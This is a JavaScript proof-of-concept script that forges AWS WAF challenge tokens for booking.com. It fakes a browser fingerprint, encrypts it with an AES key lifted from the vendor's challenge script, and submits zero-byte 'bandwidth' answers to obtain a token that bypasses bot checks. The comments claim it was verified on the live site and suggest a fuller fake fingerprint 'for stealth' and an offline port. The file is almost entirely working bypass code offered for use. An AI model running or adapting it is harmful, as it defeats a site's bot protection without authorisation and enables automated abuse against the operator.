// AwsToken PoC — generate a valid aws-waf-token via the NetworkBandwidth challenge.
// VERIFIED 2026-06-16 on booking.com: mp_verify -> 200 {token}; token installed as cookie
// -> GET booking.com returns 200, NOT challenged. Even a minimal synthetic fingerprint works
// (difficulty-1 NetworkBandwidth does not deep-validate fingerprint content at issuance).
//
// Run in the booking.com page context (real Chrome TLS + cookies + WebCrypto).
// Offline port (Node/Python) = same logic; only open question is TLS fingerprint on the
// awswaf endpoints (they returned CORS:* and 200, so likely fine).

async function generateAwsWafToken() {
  const BASE = 'https://d8c14d4960ca.edge.sdk.awswaf.com/d8c14d4960ca/a18a4859af9c'; // rotates per deploy
  const KEY_HEX = "6f71a512b1e035eaab53d8be73120d3fb68a0ca346b9560aab3e5cdf753d5e98"; // hardcoded AES-256 key in challenge.js
  const SIZE = {1:1024, 2:10240, 3:102400, 4:1048576, 5:10485760}; // NetworkBandwidth zero-byte count by difficulty

  const hx = h => { const a=new Uint8Array(h.length/2); for(let i=0;i<a.length;i++) a[i]=parseInt(h.substr(i*2,2),16); return a; };
  const toHex = u => Array.from(u).map(b=>b.toString(16).padStart(2,'0')).join('');
  const b64 = u => btoa(String.fromCharCode.apply(null, u));
  const crc32 = bytes => { let c=0xFFFFFFFF; for(let i=0;i<bytes.length;i++){ c^=bytes[i]; for(let j=0;j<8;j++) c=(c>>>1)^(0xEDB88320 & -(c&1)); } return ((c^0xFFFFFFFF)>>>0).toString(16).toUpperCase().padStart(8,'0'); };

  // 1. fetch fresh challenge
  const inp = await (await fetch(BASE+'/inputs?client=browser', {headers:{accept:'*/*'}})).json();
  const cin = JSON.parse(atob(inp.challenge.input));
  if (cin.challenge_type !== 'NetworkBandwidth') throw new Error('got '+cin.challenge_type+' (PoW path not implemented)');

  // 2. fingerprint (replace with a full real fp for stealth; minimal works for token issuance)
  const FP = { userAgent: navigator.userAgent, webDriver: !!navigator.webdriver, version:"2.4.0",
               id: crypto.randomUUID(), screenInfo:[screen.width,screen.height].join('-'),
               canvas:{hash:1319896327}, plugins:[] };
  const fpJson = JSON.stringify(FP);
  const checksum = crc32(new TextEncoder().encode(fpJson));     // CRC32 IEEE, 8 upper hex
  const plaintext = checksum + '#' + fpJson;                    // plaintext = "<crc>#<json>"

  // 3. AES-256-GCM encrypt -> Zoey.Present = base64(iv12)::hex(tag16)::hex(ct)
  const key = await crypto.subtle.importKey("raw", hx(KEY_HEX), {name:"AES-GCM"}, false, ["encrypt"]);
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const enc = new Uint8Array(await crypto.subtle.encrypt({name:"AES-GCM", iv}, key, new TextEncoder().encode(plaintext)));
  const ct = enc.slice(0, enc.length-16), tag = enc.slice(enc.length-16);
  const Present = b64(iv) + "::" + toHex(tag) + "::" + toHex(ct);

  // 4. solution_data = base64 of N zero bytes
  const solution_data = b64(new Uint8Array(SIZE[cin.difficulty] || 1024));

  // 5. POST mp_verify (multipart)
  const metadata = { challenge: inp.challenge, solution: null,
                     signals: [{name:"Zoey", value:{Present}}], checksum,
                     existing_token: null, client:"Browser", domain:"booking.com",
                     metrics: [{name:"1", value:90, unit:"2"}] };
  const fd = new FormData();
  fd.append('solution_data', solution_data);
  fd.append('solution_metadata', JSON.stringify(metadata));
  const r = await fetch(BASE+'/mp_verify', {method:'POST', body: fd});
  const j = await r.json();
  return j.token; // "<uuid>:<b64>:<b64>"
}
